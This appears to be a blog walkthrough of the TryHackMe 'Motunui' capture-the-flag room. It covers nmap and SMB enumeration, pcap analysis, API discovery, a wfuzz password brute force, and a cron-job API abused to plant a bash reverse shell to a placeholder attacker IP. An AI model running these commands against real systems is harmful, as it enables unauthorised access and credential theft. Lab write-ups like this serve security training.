# TryHackMe Walkthrough: Motunui

> Source: https://medium.com/@abouzennar/tryhackme-walkthrough-motunui-893b8c3412e4

## Recon:

As always, the first step is to run an Nmap scan to see what open ports and services we’re dealing with. I used the following command:

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ nmap -sCV 10.10.223.158  
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-14 11:54 EDT  
Nmap scan report for 10.10.223.158  
Host is up (0.14s latency).  
Not shown: 995 filtered tcp ports (no-response)  
PORT STATE SERVICE VERSION  
22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)  
| ssh-hostkey:   
| 2048 20:f4:43:ac:39:fe:94:13:7a:ad:3d:e6:5f:b4:7e:71 (RSA)  
| 256 49:8c:75:e1:78:e9:72:65:de:c9:14:74:0f:d4:1a:81 (ECDSA)  
|_ 256 0b:b6:27:f9:ad:ed:22:a9:90:ac:9e:b3:85:1b:aa:96 (ED25519)  
80/tcp open http Apache httpd 2.4.29 ((Ubuntu))  
|_http-title: Apache2 Ubuntu Default Page: It works  
|_http-server-header: Apache/2.4.29 (Ubuntu)  
139/tcp open netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)  
445/tcp open netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)  
3000/tcp open ppp?  
| fingerprint-strings:   
| FourOhFourRequest:   
| HTTP/1.1 404 Not Found  
| Content-Security-Policy: default-src 'none'  
| X-Content-Type-Options: nosniff  
| Content-Type: text/html; charset=utf-8  
| Content-Length: 174  
| Date: Thu, 14 Aug 2025 15:55:27 GMT  
| Connection: close  
| <!DOCTYPE html>  
| <html lang="en">  
| <head>  
| <meta charset="utf-8">  
| <title>Error</title>  
| </head>  
| <body>  
| <pre>Cannot GET /nice%20ports%2C/Tri%6Eity.txt%2ebak</pre>  
| </body>  
| </html>  
| GetRequest:   
| HTTP/1.1 404 Not Found  
| Content-Security-Policy: default-src 'none'  
| X-Content-Type-Options: nosniff  
| Content-Type: text/html; charset=utf-8  
| Content-Length: 139  
| Date: Thu, 14 Aug 2025 15:55:24 GMT  
| Connection: close  
| <!DOCTYPE html>  
| <html lang="en">  
| <head>  
| <meta charset="utf-8">  
| <title>Error</title>  
| </head>  
| <body>  
| <pre>Cannot GET /</pre>  
| </body>  
| </html>  
| HTTPOptions:   
| HTTP/1.1 404 Not Found  
| Content-Security-Policy: default-src 'none'  
| X-Content-Type-Options: nosniff  
| Content-Type: text/html; charset=utf-8  
| Content-Length: 143  
| Date: Thu, 14 Aug 2025 15:55:25 GMT  
| Connection: close  
| <!DOCTYPE html>  
| <html lang="en">  
| <head>  
| <meta charset="utf-8">  
| <title>Error</title>  
| </head>  
| <body>  
| <pre>Cannot OPTIONS /</pre>  
| </body>  
|_ </html>  
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :  
SF-Port3000-TCP:V=7.95%I=7%D=8/14%Time=689E06ED%P=x86_64-pc-linux-gnu%r(Ge  
SF:tRequest,168,"HTTP/1\.1\x20404\x20Not\x20Found\r\nContent-Security-Poli  
SF:cy:\x20default-src\x20'none'\r\nX-Content-Type-Options:\x20nosniff\r\nC  
SF:ontent-Type:\x20text/html;\x20charset=utf-8\r\nContent-Length:\x20139\r  
SF:\nDate:\x20Thu,\x2014\x20Aug\x202025\x2015:55:24\x20GMT\r\nConnection:\  
SF:x20close\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=\"en\">\n<head>\n<met  
SF:a\x20charset=\"utf-8\">\n<title>Error</title>\n</head>\n<body>\n<pre>Ca  
SF:nnot\x20GET\x20/</pre>\n</body>\n</html>\n")%r(HTTPOptions,16C,"HTTP/1\  
SF:.1\x20404\x20Not\x20Found\r\nContent-Security-Policy:\x20default-src\x2  
SF:0'none'\r\nX-Content-Type-Options:\x20nosniff\r\nContent-Type:\x20text/  
SF:html;\x20charset=utf-8\r\nContent-Length:\x20143\r\nDate:\x20Thu,\x2014  
SF:\x20Aug\x202025\x2015:55:25\x20GMT\r\nConnection:\x20close\r\n\r\n<!DOC  
SF:TYPE\x20html>\n<html\x20lang=\"en\">\n<head>\n<meta\x20charset=\"utf-8\  
SF:">\n<title>Error</title>\n</head>\n<body>\n<pre>Cannot\x20OPTIONS\x20/<  
SF:/pre>\n</body>\n</html>\n")%r(FourOhFourRequest,18B,"HTTP/1\.1\x20404\x  
SF:20Not\x20Found\r\nContent-Security-Policy:\x20default-src\x20'none'\r\n  
SF:X-Content-Type-Options:\x20nosniff\r\nContent-Type:\x20text/html;\x20ch  
SF:arset=utf-8\r\nContent-Length:\x20174\r\nDate:\x20Thu,\x2014\x20Aug\x20  
SF:2025\x2015:55:27\x20GMT\r\nConnection:\x20close\r\n\r\n<!DOCTYPE\x20htm  
SF:l>\n<html\x20lang=\"en\">\n<head>\n<meta\x20charset=\"utf-8\">\n<title>  
SF:Error</title>\n</head>\n<body>\n<pre>Cannot\x20GET\x20/nice%20ports%2C/  
SF:Tri%6Eity\.txt%2ebak</pre>\n</body>\n</html>\n");  
Service Info: Host: MOTUNUI; OS: Linux; CPE: cpe:/o:linux:linux_kernel
Host script results:  
|_nbstat: NetBIOS name: MOTUNUI, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)  
| smb-os-discovery:   
| OS: Windows 6.1 (Samba 4.7.6-Ubuntu)  
| Computer name: motunui  
| NetBIOS computer name: MOTUNUI\x00  
| Domain name: \x00  
| FQDN: motunui  
|_ System time: 2025-08-14T15:55:30+00:00  
| smb2-security-mode:   
| 3:1:1:   
|_ Message signing enabled but not required  
| smb2-time:   
| date: 2025-08-14T15:55:30  
|_ start_date: N/A  
| smb-security-mode:   
| account_used: guest  
| authentication_level: user  
| challenge_response: supported  
|_ message_signing: disabled (dangerous, but default)  
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
Nmap done: 1 IP address (1 host up) scanned in 83.21 seconds

There is 4 open ports and there are **ssh**,**smb** and **http.**

## **Enumeration:**

Since ports **139** and **445** are open and running **Samba 4.7.6**, I started with SMB enumeration to check for accessible shares or leaked files.

enum4linux -a <target$ip>
From the results, I identified the following shares:

===================( Share Enumeration on 10.10.223.158 )===============  
 Sharename Type Comment  
 print$ Disk Printer Drivers  
 traces Disk Network shared files  
 IPC$ IPC IPC Service (motunui server (Samba, Ubuntu))
The **traces** share stood out as potentially interesting.

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ smbclient //10.10.223.158/traces  
Password for [WORKGROUP\kali]:  
Try "help" to get a list of possible commands.  
smb: \> ls  
 . D 0 Wed Jul 8 23:48:54 2020  
 .. D 0 Wed Jul 8 23:48:27 2020  
 moana D 0 Wed Jul 8 23:50:12 2020  
 maui D 0 Mon Aug 3 12:22:03 2020  
 tui D 0 Wed Jul 8 23:50:40 2020
19475088 blocks of size 1024. 11272844 blocks available  
smb: \> cd moana  
smb: \moana\> ls  
 . D 0 Wed Jul 8 23:50:12 2020  
 .. D 0 Wed Jul 8 23:48:54 2020  
 ticket_64947.pcapng N 0 Tue Jul 7 12:51:43 2020  
 ticket_31762.pcapng N 0 Tue Jul 7 12:51:28 2020

19475088 blocks of size 1024. 11272844 blocks available  
smb: \moana\> cd ..  
smb: \> ls  
 . D 0 Wed Jul 8 23:48:54 2020  
 .. D 0 Wed Jul 8 23:48:27 2020  
 moana D 0 Wed Jul 8 23:50:12 2020  
 maui D 0 Mon Aug 3 12:22:03 2020  
 tui D 0 Wed Jul 8 23:50:40 2020  
cd  
 19475088 blocks of size 1024. 11272844 blocks available  
smb: \> cd maui  
smb: \maui\> ls  
 . D 0 Mon Aug 3 12:22:03 2020  
 .. D 0 Wed Jul 8 23:48:54 2020  
 ticket_6746.pcapng N 79296 Mon Aug 3 12:21:16 2020

19475088 blocks of size 1024. 11272844 blocks available  
smb: \maui\> mget ticket_6746.pcapng  
Get file ticket_6746.pcapng? yes   
getting file \maui\ticket_6746.pcapng of size 79296 as ticket_6746.pcapng (22.2 KiloBytes/sec) (average 22.2 KiloBytes/sec)

Inside the **trcaes** share, I found a network capture file called ticket_6746.pcapng.

I downloaded it locally from the SMB share.

And after that i opened the file in **Wireshark** for analysis:

Press enter or click to view image in full size

![Image 1](https://miro.medium.com/v2/resize:fit:700/1*_VcGPpCSfZzE5vxQYAeVWg.png)

Browsing through the capture, I noticed some HTTP traffic. Following one of the HTTP streams revealed a file transfer named **_dashboard.png_**

Press enter or click to view image in full size

![Image 2](https://miro.medium.com/v2/resize:fit:700/1*ROJ9mvQMw61JW7HcZZavpQ.png)

Opening the image revealed a screenshot of what appeared to be a dashboard ,but more importantly, it contained a **hidden subdomain** reference:

The subdomain is **_d3v3lopm3nt._**

After i accessed the subdomain i used **gobuster** to do some brute forcing for subdomains:

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ sudo gobuster dir -u d3v3lopm3nt.motunui.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  
===============================================================  
Gobuster v3.0.1  
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)  
===============================================================  
[+] Url: http://d3v3lopm3nt.motunui.thm  
[+] Threads: 10  
[+] Wordlist: /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  
[+] Status codes: 200,204,301,302,307,401,403  
[+] User Agent: gobuster/3.0.1  
[+] Timeout: 10s  
===============================================================  
2020/10/18 10:08:47 Starting gobuster  
===============================================================  
/docs (Status: 301)  
/javascript (Status: 301)  
Progress: 9935 / 220561 (4.50%)^C  
[!] Keyboard interrupt detected, terminating.  
===============================================================  
2020/10/18 10:09:26 Finished  
===============================================================
Found directory called **docs**:

The document revealed details about an internal API running on `api.motunui.thm:3000`

Armed with the API documentation from **d3v3lopm3nt.motunui.thm**, I targeted the **/login** endpoint on **api.motunui.thm:3000** using **curl**

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ curl -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin"}' -XPOST http://api.motunui.thm:3000/v2/login 
{"error":"invalid credentials"}

After failing to authenticate against the**/v2/login** endpoint, I considered that older API versions might still be accessible and could reveal useful information.

## Get AnouartheG’s stories in your inbox

Join Medium for free to get updates from this writer.

Remember me for faster sign in

I replaced **/v2/** in the URL with **/v1/** and accessed the login route in my browser:

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ curl http://api.motunui.thm:3000/v1/login
{"message":"please get maui to update these routes"}

This endpoint responded with a message revealing a potential username,with this information we can use the username to **bruteforce** the login api with **fuzz**

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ wfuzz -w /usr/share/wordlists/rockyou.txt -c -H 'Content-Type: application/json'   
-d '{"username":"maui","password":"FUZZ"}' --hh 31 -t 50 http://api.motunui.thm:3000/v2/login  
 ********************************************************   
* Wfuzz 3.0.3 - The Web Fuzzer *  
 ******************************************************** 
Target: http://api.motunui.thm:3000/v2/login  
Total requests: 6163

===================================================================  
ID Response Lines Word Chars Payload   
===================================================================

000004343: 200 0 L 1 W 19 Ch <"password">

And now we have the password of maui

┌──(kali㉿kali)-[~/CTF/motunui]  
└─$ wfuzz curl -H 'Content-Type: application/json' -d '{"username":"maui","password":"<redacted_password>"}' -XPOST http://api.motunui.thm:3000/v2/login
{"hash":"<"hash">"}

## **Exploit:**

This**hash** serves as an authentication token for other API endpoints, such as **/jobs**.

From the API documentation, I knew that:

*   **GET /jobs** → Lists cron jobs for the authenticated user.
*   **POST /jobs** → Creates a new cron job.

By sending a POST request with my **hash**, I could schedule commands to run on the target system to get a **reverse shell**

Victim:  
curl -H 'Content-Type: application/json' \  
 -d '{"hash":"<HASH>", "job":"* * * * * /bin/bash -c \'bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1\'"}' \  
 -X POST http://api.motunui.thm:3000/v2/jobs
Atacker:  
nc -lvnp <port>

_And we got a reverse shell._

## Privilege Escalation:

www-data@motunui:/home/moana$ cat read_me 
I know you've been on vacation and the last thing you want is me nagging you.  
But will you please consider not using the same password for all services? It puts us all at risk.  
I have started planning the new network design in packet tracer, and since you're 'the best engineer this <redacted_password> has seen', go find it and finish it.

While exploring the compromised system, I found a file discussing:

*   **Credential reuse by user _moana_**
*   **A new network design in Cisco Packet Tracer**

Since Cisco Packet Tracer project files typically have the **.pkt** extension, I searched the target for any matching files:

www-data@motunui:/home/moana$ find / -type f -iname '*pkt' -ls 2>/dev/null  
 926350 76 -rwxrwxrwx 1 moana moana 75918 Jul 9 03:19 /etc/network.pkt
We found the file,so now we need to get information from it and we can do that anly with using **packet tracer,**so i used cisco packet tracer and i found some credentials.

Press enter or click to view image in full size

![Image 3](https://miro.medium.com/v2/resize:fit:700/1*ncsyjWdc-ASzobTLGSmcUA.png)

Now let’s login to moana acc with this crendentials in ssh.

Press enter or click to view image in full size

![Image 4](https://miro.medium.com/v2/resize:fit:700/1*3EN9N6T5TE99z2uVixQ2Pw.png)

And we got the first flag.

After multiple failed attempts to escalate privileges to root, I decided to look for credentials that might allow root access.

*   After a **deep search**, I revisited the **ticket file** we found earlier.
*   Inside the file, I discovered **root credentials transmitted over HTTP**, which could be leveraged for privilege escalation.

**Key takeaway:** Sensitive credentials were stored insecurely and transmitted over an unencrypted protocol, highlighting a serious security risk.
